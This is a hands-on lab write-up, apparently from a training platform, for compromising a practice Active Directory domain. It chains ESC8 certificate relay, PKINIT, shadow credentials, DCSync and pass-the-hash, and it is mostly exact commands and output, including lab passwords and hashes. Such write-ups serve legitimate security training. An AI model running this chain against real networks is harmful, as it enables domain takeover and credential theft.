## Pass the Certificate

1. check certificate authority's `/certsrv`.

<p align="center">
  <img src="screenshots/certsrv.png" alt="certsrv.png" width="1000">
</p>

2. use certipy to listen for inbound connections and relay them to the web enrollment service.

```
sudo certipy-ad relay -target "http://$target_ip_ca/certsrv/certfnsh.asp" -template KerberosAuthentication
```

<p align="center">
  <img src="screenshots/certipy.png" alt="certipy.png" width="1000">
</p>

3. install [krbrelayx](https://github.com/dirkjanm/krbrelayx) for printerbug.

```
sudo apt install -y krbrelayx
```

4. use printerbug to force the domain controller to authenticate to the attacker machine.

```
printerbug inlanefreight.local/wwhite:"package5shores_topher1"@$target_ip_dc 10.10.15.148
```

output:
```
[*] Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Attempting to trigger authentication via rprn RPC at 10.129.28.54
[*] Bind OK
[*] Got handle
RPRN SessionError: code: 0x6ba - RPC_S_SERVER_UNAVAILABLE - The RPC server is unavailable.
[*] Triggered RPC backconnect, this may or may not have worked
```

certipy output:
```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting http://10.129.28.52/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] (SMB): Received connection from 10.129.28.54, attacking target http://10.129.28.52
[+] Using target: http://10.129.28.52/certsrv/certfnsh.asp...
[+] Base URL: http://10.129.28.52
[+] Path: /certsrv/certfnsh.asp
[+] Using timeout: 10
[+] Using path: /certsrv/certfnsh.asp
[+] Using path: /certsrv/certfnsh.asp
[*] HTTP Request: GET http://10.129.28.52/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.129.28.52/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.129.28.52/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[+] HTTP server returned status code 200, treating as successful login
[*] (SMB): Authenticating connection from INLANEFREIGHT/DC01$@10.129.28.54 against http://10.129.28.52 SUCCEED [1]
[+] Generating RSA key
[*] Requesting certificate for 'INLANEFREIGHT\\DC01$' based on the template 'KerberosAuthentication'
[*] http://INLANEFREIGHT/DC01$@10.129.28.52 [1] -> HTTP Request: POST http://10.129.28.52/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] (SMB): Received connection from 10.129.28.54, attacking target http://10.129.28.52
[+] Using target: http://10.129.28.52/certsrv/certfnsh.asp...
[+] Base URL: http://10.129.28.52
[+] Path: /certsrv/certfnsh.asp
[+] Using timeout: 10
[+] Using path: /certsrv/certfnsh.asp
[+] Using path: /certsrv/certfnsh.asp
[*] HTTP Request: GET http://10.129.28.52/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.129.28.52/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] Certificate issued with request ID 32
[*] Retrieving certificate for request ID: 32
[*] http://INLANEFREIGHT/DC01$@10.129.28.52 [1] -> HTTP Request: GET http://10.129.28.52/certsrv/certnew.cer?ReqID=32 "HTTP/1.1 200 OK"
[*] Got certificate with multiple identities
    DNS Host Name: 'DC01.inlanefreight.local'
    DNS Host Name: 'inlanefreight.local'
    DNS Host Name: 'INLANEFREIGHT'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'dc01$_inlanefreight$_inlanefreight.pfx'
[+] Attempting to write data to 'dc01$_inlanefreight$_inlanefreight.pfx'
[+] Data written to 'dc01$_inlanefreight$_inlanefreight.pfx'
[*] Wrote certificate and private key to 'dc01$_inlanefreight$_inlanefreight.pfx'
[*] Exiting...
```

pfx obtained. pkinit to tgt can now be performed.

---

### gettgtpkinit (pkinit)

5. clone [PKINITtools](https://github.com/dirkjanm/PKINITtools.git).

```
git clone https://github.com/dirkjanm/PKINITtools.git && cd PKINITtools
```

6. create a python virtual environment.

```
python3 -m venv .venv
```

7. switch shell session to the venv.

```
source .venv/bin/activate
```

8. install [PKINITtools](https://github.com/dirkjanm/PKINITtools/blob/master/requirements.txt)' dependencies.

```
pip3 install -r requirements.txt
```

9. extract tgt.

```
python3 gettgtpkinit.py -cert-pfx ../'dc01$_inlanefreight$_inlanefreight.pfx' -dc-ip $target_ip_dc 'inlanefreight.local/dc01$' /tmp/dc.ccache
```

output:
```
2026-12-17 13:06:40,879 minikerberos INFO     Loading certificate and key from file
2026-12-17 13:06:40,950 minikerberos INFO     Requesting TGT
2026-12-17 13:06:52,766 minikerberos INFO     AS-REP encryption key (you might need this later):
2026-12-17 13:06:52,767 minikerberos INFO     8ed6b3bb7eef71344a3f0ef0f236c5630d2d305d90c9caab95859d69004aa3b7
2026-12-17 13:06:52,771 minikerberos INFO     Saved TGT to file
```

`-cert-pfx` - the pfx file.

`-dc-ip` - domain controller ip address.

`'inlanefreight.local/dc01$'` - principal.

`/tmp/dc.ccache` - tgt name.

this command is manual and explicit: spell out the principal and the output path, and it does only the tgt step. to get the hash afterward run `getnthash.py` from PKINITtools.

### certipy-ad auth (pkinit)

10. this command is a wrapper that infers the principal from the cert, auto-names the ccache, and chains tgt + unpac-the-hash (extract nt hash) in one shot.

```
certipy-ad auth -pfx 'dc01$_inlanefreight$_inlanefreight.pfx' -dc-ip $target_ip_dc
```

`-pfx` - the pfx file.

`-dc-ip` - domain controller ip address.

output:
```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC01.inlanefreight.local'
[*]     SAN DNS Host Name: 'inlanefreight.local'
[*]     SAN DNS Host Name: 'INLANEFREIGHT'
[*] Found multiple identities in certificate
[*] Please select an identity:
    [0] DNS Host Name: 'DC01.inlanefreight.local' (DC01$@inlanefreight.local)
    [1] DNS Host Name: 'inlanefreight.local' (inlanefreight$@local)
    [2] DNS Host Name: 'INLANEFREIGHT' (INLANEFREIGHT@unknown)
> 0
[*] Using principal: 'dc01$@inlanefreight.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
[*] Wrote credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
[*] Got hash for 'dc01$@inlanefreight.local': aad3b435b51404eeaad3b435b51404ee:88fde7e129e9e3e86bf6030e6bdc333c
```

---

### pywhisker + getpkinit (shadow credentials)

11. clone [pywhisker](https://github.com/ShutdownRepo/pywhisker.git).

```
git clone https://github.com/ShutdownRepo/pywhisker.git && cd pywhisker/
```

12. (if not deactivited) create a python virtual environment.

```
python3 -m venv .venv
```

13. switch shell session to the venv.

```
source .venv/bin/activate
```

14. install [pywhisker](https://github.com/ShutdownRepo/pywhisker.git)’s dependencies.

```
pip3 install -r requirements.txt
```

15. write the public key to the victim user's `msDS-KeyCredentialLink` attribute.

```
python3 ./pywhisker/pywhisker.py --dc-ip $target_ip_dc -d inlanefreight.local -u wwhite -p 'package5shores_topher1' --target jpinkman --action add
```

output:
```
[*] Searching for the target account
[*] Target user found: CN=Jesse Pinkman,CN=Users,DC=inlanefreight,DC=local
[*] Generating certificate
[*] Certificate generated
[*] Generating KeyCredential
[*] KeyCredential generated with DeviceID: d58def29-83c5-5e62-7413-254ad36a9e20
[*] Updating the msDS-KeyCredentialLink attribute of jpinkman
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[*] Converting PEM -> PFX with cryptography: iJhDGswo.pfx
/home/kali/htb/pass-the-certificate/pywhisker/./pywhisker/pywhisker.py:132: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] PFX exported to: iJhDGswo.pfx
[i] Password for PFX: AwRW1OzpN0AKdxu6XnNB
[+] Saved PFX (#PKCS12) certificate & key at path: iJhDGswo.pfx
[*] Must be used with password: AwRW1OzpN0AKdxu6XnNB
[*] A TGT can now be obtained with PKINITtools (https://github.com/dirkjanm/PKINITtools) or Certipy (https://github.com/ly4k/Certipy)
```

16. (if not deactivated) install [PKINITtools](https://github.com/dirkjanm/PKINITtools/blob/master/requirements.txt)' dependencies.

```
pip3 install -r PKINITtools/requirements.txt
```

17. extract tgt.

```
python3 ./PKINITtools/gettgtpkinit.py -cert-pfx ./pywhisker/iJhDGswo.pfx -pfx-pass 'AwRW1OzpN0AKdxu6XnNB' -dc-ip $target_ip_dc inlanefreight.local/jpinkman /tmp/jpinkman.ccache
```

output:
```
2026-12-17 13:51:27,060 minikerberos INFO     Loading certificate and key from file
2026-12-17 13:51:27,079 minikerberos INFO     Requesting TGT
2026-12-17 13:51:50,936 minikerberos INFO     AS-REP encryption key (you might need this later):
2026-12-17 13:51:50,937 minikerberos INFO     5876a46a6bd30a6a41a1ab8d4af82ca00e5b2e9975eeb6f6cd7b183a7b42a424
2026-12-17 13:51:50,941 minikerberos INFO     Saved TGT to file
```

### certipy-ad shadow auto

18. add a temporary key credential, authenticate to retrieve the nt hash, then restore the original state to clean up.

```
certipy-ad shadow auto -u wwhite@inlanefreight.local -p 'package5shores_topher1' -account jpinkman -dc-ip $target_ip_dc
```

output:
```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'jpinkman'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '0d99c3b17cce46b2bff65717ba3ded5d'
[*] Adding Key Credential with device ID '0d99c3b17cce46b2bff65717ba3ded5d' to the Key Credentials for 'jpinkman'
[*] Successfully added Key Credential with device ID '0d99c3b17cce46b2bff65717ba3ded5d' to the Key Credentials for 'jpinkman'
[*] Authenticating as 'jpinkman' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'jpinkman@inlanefreight.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'jpinkman.ccache'
[*] Wrote credential cache to 'jpinkman.ccache'
[*] Trying to retrieve NT hash for 'jpinkman'
[*] Restoring the old Key Credentials for 'jpinkman'
[*] Successfully restored the old Key Credentials for 'jpinkman'
[*] NT hash for 'jpinkman': 9d995e5865f9dbfc701210466f0c78fe
```

---

### evil-winrm

19. import `jpinkman`'s tgt.

```
export KRB5CCNAME=jpinkman.ccache
```

20. install kerberos client.

```
sudo apt install krb5-user
```

21. edit the `/etc/hosts` file.

```
cat /etc/hosts
```

output:
```
...

10.129.234.174 inlanefreight.local   inlanefreight   dc01.inlanefreight.local  dc01

...
```

22. configure the `/etc/krb5.conf` file.

```
cat /etc/krb5.conf
```

output:
```
[libdefaults]
        default_realm = INLANEFREIGHT.LOCAL

...

[realms]
        INLANEFREIGHT.LOCAL = {
                kdc = inlanefreight.local

...

```

23. remote powershell to `DC01` with `jpinkman`'s tgt.

```
evil-winrm -i dc01.inlanefreight.local -r inlanefreight.local
```

`-i` - target to connect to.

`-r` - kerberos realm. (authenticate with kerberos)

output:
```
Info: Connection successful
*Evil-WinRM* PS C:\Users\jpinkman\Documents> 
```

24. read `flag.txt` on `jpinkman`'s desktop.

```
*Evil-WinRM* PS C:\Users\jpinkman\Documents> type "C:/Users/jpinkman/Desktop/flag.txt"
```

25. import `DC01$`'s tgt.

```
export KRB5CCNAME=dc01.ccache
```

26. perform kerberos dcsync with the tgt.

```
impacket-secretsdump -k -no-pass -dc-ip $target_ip_dc -just-dc-user Administrator 'INLANEFREIGHT.LOCAL/DC01$'@DC01.INLANEFREIGHT.LOCAL
```

`-k` - use `KRB5CCNAME`.

`-no-pass` - don't ask for a password.

`-dc-ip` - domain controller ip address.

`-just-dc-user Administrator` - dump `Administrator`'s secrets only.

`'INLANEFREIGHT.LOCAL/DC01$'@DC01.INLANEFREIGHT.LOCAL` - identity (DC01$) and dc to hit.

output:
```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fd02e525dd676fd8ca04e200d265f20c:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:ec2223ff4c0bce238aa04d30be0fe9e634495f9449c0c25307c66d7c12d8f93a
Administrator:aes128-cts-hmac-sha1-96:ffb8855b50dd1bf538c8001620c4f1d1
Administrator:des-cbc-md5:a1f262b50b64c46b
[*] Cleaning up...
```

`Administrator` nthash is `fd02e525dd676fd8ca04e200d265f20c`.

27. remote powershell to DC01 with `Administrator`’s nt hash.

```
evil-winrm -i dc01.inlanefreight.local -u Administrator -H fd02e525dd676fd8ca04e200d265f20c
```

output:
```
*Evil-WinRM* PS C:\Users\Administrator\Documents> 
```

28. read `flag.txt` on `Administrator`'s desktop.

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> type "C:/Users/Administrator/Desktop/flag.txt"
```